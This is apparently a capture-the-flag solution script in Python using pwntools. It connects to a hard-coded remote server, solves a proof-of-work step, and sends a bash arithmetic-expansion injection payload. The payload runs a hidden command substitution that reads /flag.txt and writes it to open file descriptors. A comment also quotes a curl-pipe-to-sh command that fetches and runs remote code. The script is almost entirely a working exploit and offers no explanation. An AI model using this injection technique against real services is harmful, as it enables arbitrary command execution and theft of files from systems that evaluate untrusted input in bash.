#!/usr/bin/env python3
from pwn import *
import subprocess
import re

HOST = "35.245.30.212"
PORT = 5000

def solve_pow(challenge_line):
    # Extract the PoW challenge
    # Format: curl -sSfL https://pwn.red/pow | sh -s s.XXX.YYY
    match = re.search(r'sh -s (s\.[A-Za-z0-9+/=]+\.[A-Za-z0-9+/=]+)', challenge_line)
    if not match:
        print(f"Could not parse PoW challenge from: {challenge_line}")
        return None

    challenge = match.group(1)
    print(f"[*] PoW challenge: {challenge}")

    # Solve the PoW
    result = subprocess.run(
        ['bash', '/tmp/pow', challenge],
        capture_output=True,
        text=True,
        timeout=120
    )

    solution = result.stdout.strip()
    print(f"[*] PoW solution: {solution}")
    return solution

def main():
    print(f"[*] Connecting to {HOST}:{PORT}")
    conn = remote(HOST, PORT)

    # Read the PoW prompt
    pow_prompt = conn.recvuntil(b'solution:').decode()
    print(pow_prompt)

    # Find and solve PoW
    lines = pow_prompt.split('\n')
    for line in lines:
        if 'sh -s' in line:
            solution = solve_pow(line)
            if solution:
                conn.sendline(solution.encode())
                break

    # Now we should get the lottery prompt
    response = conn.recvuntil(b'(hex):').decode()
    print(response)

    # Try high-numbered fds that jail might use for network
    payload = b'0+a[$(for i in $(seq 3 20); do cat /flag.txt >&$i 2>/dev/null; done; echo 0)], PATH=0'

    print(f"[*] Sending payload: {payload.decode()}")
    conn.sendline(payload)

    # Get all response
    try:
        response = conn.recvall(timeout=5).decode()
        print(f"[*] Response:\n{response}")
    except:
        response = conn.recv(timeout=5).decode()
        print(f"[*] Response:\n{response}")

    conn.close()

if __name__ == "__main__":
    main()
